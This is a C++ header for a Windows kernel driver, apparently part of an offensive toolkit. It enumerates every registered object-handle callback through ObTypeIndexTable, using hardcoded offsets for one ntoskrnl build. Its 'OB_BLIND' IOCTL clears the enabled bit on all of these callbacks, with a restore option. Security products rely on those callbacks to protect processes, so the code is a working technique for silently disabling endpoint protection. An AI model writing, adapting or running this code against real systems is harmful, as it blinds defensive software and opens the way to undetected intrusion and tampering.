#pragma once
#ifndef VENICE_OBJCALLBACKS_HPP
#define VENICE_OBJCALLBACKS_HPP

#include <ntifs.h>
#include <stddef.h>
#include "helper.hpp"

//
// ============================================================
// P3-4 Object (handle) callback enumeration / blinding
//
// 0x915 OB_QUERY : enumerate every OBJECT_TYPE.CallbackList entry found
//                  through ObTypeIndexTable (Process, Thread, ...).
// 0x916 OB_BLIND : Action 0 = clear the Enabled bit (+0x14 bit0) of every
//                  entry (originals saved); Action 1 = restore.
//
// Layout verified against ntoskrnl 10.0.26100.10248
// (ObpPreInterceptHandleCreate disassembly + ntkrnlmp.pdb TPI):
//   _OBJECT_TYPE.Name                    +0x010 (_UNICODE_STRING)
//   _OBJECT_TYPE.Index                   +0x028 (uchar)
//   _OBJECT_TYPE.CallbackList            +0x0C8 (_LIST_ENTRY)
//   callback entry.Operations            +0x010 (ulong)
//   callback entry.Enabled/flags         +0x014 (ulong, bit0 = enabled;
//                                          kernel does: test al,1)
//   callback entry.CallbackEntry         +0x018
//   callback entry.ObjectType            +0x020
//   callback entry.PreOperation          +0x028
//   callback entry.PostOperation         +0x030
//   callback entry.Lock                  +0x038
// Symbol RVAs (ntkrnlmp.pdb 10.0.26100.10248):
//   ObTypeIndexTable 0xFC8820, PsProcessType 0xFC7AD8, PsThreadType 0xFC7B08
//
// The kernel checks the Enabled bit before calling Pre/PostOperation, so
// clearing it disables the callback without touching function pointers or
// unlinking list entries (no NULL-call / list race). Every pointer is
// validated before use; reads use MmCopyMemory (never raises).
// ============================================================
//

#define IOCTL_HELPER_OB_QUERY \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x915, METHOD_BUFFERED, FILE_READ_ACCESS | FILE_WRITE_ACCESS)
#define IOCTL_HELPER_OB_BLIND \
    CTL_CODE(FILE_DEVICE_UNKNOWN, 0x916, METHOD_BUFFERED, FILE_READ_ACCESS | FILE_WRITE_ACCESS)

#define OB_RVA_TYPE_INDEX_TABLE 0xFC8820ULL
#define OB_TYPE_COUNT 256UL
#define OB_TYPE_NAME_OFF 0x010UL
#define OB_TYPE_INDEX_OFF 0x028UL
#define OB_TYPE_CALLBACKLIST_OFF 0x0C8UL
#define OB_ENTRY_OPERATIONS_OFF 0x010UL
#define OB_ENTRY_FLAGS_OFF 0x014UL
#define OB_ENTRY_CALLBACKENTRY_OFF 0x018UL
#define OB_ENTRY_OBJECTTYPE_OFF 0x020UL
#define OB_ENTRY_PRE_OFF 0x028UL
#define OB_ENTRY_POST_OFF 0x030UL
#define OB_ENTRY_LOCK_OFF 0x038UL
#define OB_MAX_ENTRIES 64UL
#define OB_MAX_SAVED 64UL
#define OB_MAX_PER_TYPE 32UL
#define OB_TYPE_NAME_CHARS 16UL

#pragma pack(push, 8)
typedef struct _OB_ENTRY_INFO
{
    ULONGLONG ObjectType;
    ULONGLONG Entry;
    ULONGLONG CallbackEntry;
    ULONGLONG PreOperation;
    ULONGLONG PostOperation;
    ULONG TypeIndex;
    ULONG Operations;
    ULONG Flags;       // raw flags dword (+0x14)
    ULONG Enabled;     // Flags & 1
    WCHAR TypeName[OB_TYPE_NAME_CHARS];
} OB_ENTRY_INFO, *POB_ENTRY_INFO;

typedef struct _OB_QUERY_REQUEST
{
    ULONG MaxEntries;     // in: 1..OB_MAX_ENTRIES
    ULONG EntryCount;     // out
    NTSTATUS ResultStatus;
    ULONG TypeCount;      // out: valid OBJECT_TYPE entries found
    ULONG CallbackTypes;  // out: types with a non-empty CallbackList
    ULONG Reserved;
    OB_ENTRY_INFO Entries[OB_MAX_ENTRIES];
} OB_QUERY_REQUEST, *POB_QUERY_REQUEST;

typedef struct _OB_BLIND_REQUEST
{
    ULONG Action;          // in: 0 = disable all, 1 = restore all
    ULONG Reserved;
    NTSTATUS ResultStatus;
    ULONG Reserved2;
    ULONG AffectedCount;   // out: entries changed by this call
    ULONG AlreadyCount;    // out: entries already in the requested state
    ULONG FailedCount;     // out: entries that failed validation
    ULONG Reserved3;
} OB_BLIND_REQUEST, *POB_BLIND_REQUEST;
#pragma pack(pop)

static_assert(sizeof(OB_ENTRY_INFO) == 88, "ob entry ABI");
static_assert(sizeof(OB_QUERY_REQUEST) == 24 + OB_MAX_ENTRIES * 88, "ob query ABI");
static_assert(offsetof(OB_QUERY_REQUEST, ResultStatus) == 8, "ob query status offset");
static_assert(sizeof(OB_BLIND_REQUEST) == 32, "ob blind ABI");
static_assert(offsetof(OB_BLIND_REQUEST, ResultStatus) == 8, "ob blind status offset");

namespace helper
{
    namespace objcallbacks
    {
        struct SAVED_ENTRY
        {
            ULONGLONG Entry;
            ULONG OriginalFlags;
        };
        struct BACKUP
        {
            ULONG Count;
            SAVED_ENTRY Items[OB_MAX_SAVED];
        };

        inline BACKUP& Backup()
        {
            static BACKUP b = {};
            return b;
        }

        inline bool IsKernelPointer(ULONGLONG v)
        {
            return v >= 0xFFFF800000000000ULL;
        }

        inline bool ReadMem(ULONGLONG address, PVOID out, SIZE_T size)
        {
            MM_COPY_ADDRESS source = {};
            source.VirtualAddress = reinterpret_cast<PVOID>(address);
            SIZE_T copied = 0;
            NTSTATUS st = MmCopyMemory(out, source, size, MM_COPY_MEMORY_VIRTUAL, &copied);
            return NT_SUCCESS(st) && copied == size;
        }

        inline bool ResolveNt(ULONGLONG* nt_base)
        {
            SIZE_T size = 0;
            PVOID base = helper::process::terminate_thread_internal::ResolveNtImageBase(&size);
            if (!base || size <= OB_RVA_TYPE_INDEX_TABLE + OB_TYPE_COUNT * sizeof(ULONGLONG)) return false;
            *nt_base = reinterpret_cast<ULONGLONG>(base);
            return true;
        }

        struct TYPE_INFO
        {
            ULONGLONG Address;
            ULONG Index;
            ULONGLONG CallbackList;
            WCHAR Name[OB_TYPE_NAME_CHARS];
        };

        // Read and validate one OBJECT_TYPE (index must match the table slot).
        inline bool ReadType(ULONGLONG address, ULONG expected_index, TYPE_INFO* out)
        {
            RtlZeroMemory(out, sizeof(*out));
            if (!IsKernelPointer(address)) return false;
            UCHAR raw[OB_TYPE_CALLBACKLIST_OFF + 0x10] = {};
            if (!ReadMem(address, raw, sizeof(raw))) return false;
            const UCHAR index = raw[OB_TYPE_INDEX_OFF];
            if (index != static_cast<UCHAR>(expected_index)) return false;
            const USHORT name_len = *reinterpret_cast<const USHORT*>(raw + OB_TYPE_NAME_OFF);
            const ULONGLONG name_buf = *reinterpret_cast<const ULONGLONG*>(raw + OB_TYPE_NAME_OFF + 8);
            if (name_len > OB_TYPE_NAME_CHARS * sizeof(WCHAR) || (name_len & 1)) return false;
            if (name_len && !IsKernelPointer(name_buf)) return false;
            if (name_len)
            {
                WCHAR name[OB_TYPE_NAME_CHARS] = {};
                if (!ReadMem(name_buf, name, name_len)) return false;
                RtlCopyMemory(out->Name, name, name_len);
                out->Name[name_len / 2] = 0;
            }
            out->Address = address;
            out->Index = expected_index;
            out->CallbackList = address + OB_TYPE_CALLBACKLIST_OFF;
            return true;
        }

        // Walk one CallbackList. Calls sink(entry_address, fields...) for each valid entry.
        template <typename Sink>
        inline ULONG WalkType(const TYPE_INFO& type, Sink&& sink)
        {
            ULONG found = 0;
            ULONGLONG flink = 0;
            if (!ReadMem(type.CallbackList, &flink, sizeof(flink))) return 0;
            for (ULONG guard = 0; guard < OB_MAX_PER_TYPE; ++guard)
            {
                if (flink == type.CallbackList) break;
                if (!IsKernelPointer(flink)) break;
                UCHAR raw[0x40] = {};
                if (!ReadMem(flink, raw, sizeof(raw))) break;
                const ULONGLONG next = *reinterpret_cast<const ULONGLONG*>(raw + 0x00);
                const ULONG operations = *reinterpret_cast<const ULONG*>(raw + OB_ENTRY_OPERATIONS_OFF);
                const ULONG flags = *reinterpret_cast<const ULONG*>(raw + OB_ENTRY_FLAGS_OFF);
                const ULONGLONG callback_entry = *reinterpret_cast<const ULONGLONG*>(raw + OB_ENTRY_CALLBACKENTRY_OFF);
                const ULONGLONG object_type = *reinterpret_cast<const ULONGLONG*>(raw + OB_ENTRY_OBJECTTYPE_OFF);
                const ULONGLONG pre = *reinterpret_cast<const ULONGLONG*>(raw + OB_ENTRY_PRE_OFF);
                const ULONGLONG post = *reinterpret_cast<const ULONGLONG*>(raw + OB_ENTRY_POST_OFF);
                // Strong validation: the entry must point back to this object type.
                if (object_type == type.Address && operations != 0 && operations <= 3)
                {
                    sink(type, flink, operations, flags, callback_entry, pre, post);
                    ++found;
                }
                if (next == flink) break;
                flink = next;
            }
            return found;
        }

        inline NTSTATUS HandleQuery(OB_QUERY_REQUEST* request)
        {
            if (!request) return STATUS_INVALID_PARAMETER;
            request->ResultStatus = STATUS_UNSUCCESSFUL;
            request->EntryCount = 0;
            request->TypeCount = 0;
            request->CallbackTypes = 0;
            if (KeGetCurrentIrql() != PASSIVE_LEVEL) return STATUS_INVALID_DEVICE_STATE;
            if (request->MaxEntries == 0 || request->MaxEntries > OB_MAX_ENTRIES) return STATUS_INVALID_PARAMETER;

            ULONGLONG nt_base = 0;
            if (!ResolveNt(&nt_base)) return STATUS_NOT_SUPPORTED;
            ULONGLONG table[OB_TYPE_COUNT] = {};
            if (!ReadMem(nt_base + OB_RVA_TYPE_INDEX_TABLE, table, sizeof(table))) return STATUS_UNSUCCESSFUL;

            ULONG entries = 0;
            for (ULONG i = 0; i < OB_TYPE_COUNT; ++i)
            {
                TYPE_INFO type = {};
                if (!ReadType(table[i], i, &type)) continue;
                ++request->TypeCount;
                ULONG type_entries = 0;
                type_entries = WalkType(type, [&](const TYPE_INFO& t, ULONGLONG entry, ULONG operations,
                    ULONG flags, ULONGLONG callback_entry, ULONGLONG pre, ULONGLONG post)
                {
                    if (entries >= request->MaxEntries) return;
                    OB_ENTRY_INFO& info = request->Entries[entries++];
                    RtlZeroMemory(&info, sizeof(info));
                    info.ObjectType = t.Address;
                    info.Entry = entry;
                    info.CallbackEntry = callback_entry;
                    info.PreOperation = pre;
                    info.PostOperation = post;
                    info.TypeIndex = t.Index;
                    info.Operations = operations;
                    info.Flags = flags;
                    info.Enabled = flags & 1UL;
                    RtlCopyMemory(info.TypeName, t.Name, sizeof(info.TypeName));
                });
                if (type_entries) ++request->CallbackTypes;
            }
            request->EntryCount = entries;
            request->ResultStatus = STATUS_SUCCESS;
            return STATUS_SUCCESS;
        }

        inline NTSTATUS HandleBlind(OB_BLIND_REQUEST* request)
        {
            if (!request) return STATUS_INVALID_PARAMETER;
            request->ResultStatus = STATUS_UNSUCCESSFUL;
            request->AffectedCount = 0;
            request->AlreadyCount = 0;
            request->FailedCount = 0;
            if (KeGetCurrentIrql() != PASSIVE_LEVEL) return STATUS_INVALID_DEVICE_STATE;
            if (request->Action > 1) return STATUS_INVALID_PARAMETER;

            auto& backup = Backup();
            if (request->Action == 1)
            {
                if (backup.Count == 0) return STATUS_NOT_FOUND;
                for (ULONG i = 0; i < backup.Count; ++i)
                {
                    const SAVED_ENTRY& saved = backup.Items[i];
                    if (!IsKernelPointer(saved.Entry)) { ++request->FailedCount; continue; }
                    *reinterpret_cast<volatile ULONG*>(saved.Entry + OB_ENTRY_FLAGS_OFF) = saved.OriginalFlags;
                    ++request->AffectedCount;
                }
                backup.Count = 0;
                request->ResultStatus = STATUS_SUCCESS;
                return STATUS_SUCCESS;
            }

            ULONGLONG nt_base = 0;
            if (!ResolveNt(&nt_base)) return STATUS_NOT_SUPPORTED;
            ULONGLONG table[OB_TYPE_COUNT] = {};
            if (!ReadMem(nt_base + OB_RVA_TYPE_INDEX_TABLE, table, sizeof(table))) return STATUS_UNSUCCESSFUL;

            for (ULONG i = 0; i < OB_TYPE_COUNT; ++i)
            {
                TYPE_INFO type = {};
                if (!ReadType(table[i], i, &type)) continue;
                WalkType(type, [&](const TYPE_INFO&, ULONGLONG entry, ULONG, ULONG flags,
                    ULONGLONG, ULONGLONG, ULONGLONG)
                {
                    if ((flags & 1UL) == 0)
                    {
                        ++request->AlreadyCount;
                        return;
                    }
                    if (backup.Count >= OB_MAX_SAVED)
                    {
                        ++request->FailedCount;
                        return;
                    }
                    backup.Items[backup.Count].Entry = entry;
                    backup.Items[backup.Count].OriginalFlags = flags;
                    ++backup.Count;
                    *reinterpret_cast<volatile ULONG*>(entry + OB_ENTRY_FLAGS_OFF) = flags & ~1UL;
                    ++request->AffectedCount;
                });
            }
            request->ResultStatus = STATUS_SUCCESS;
            return STATUS_SUCCESS;
        }
    }
}

#endif
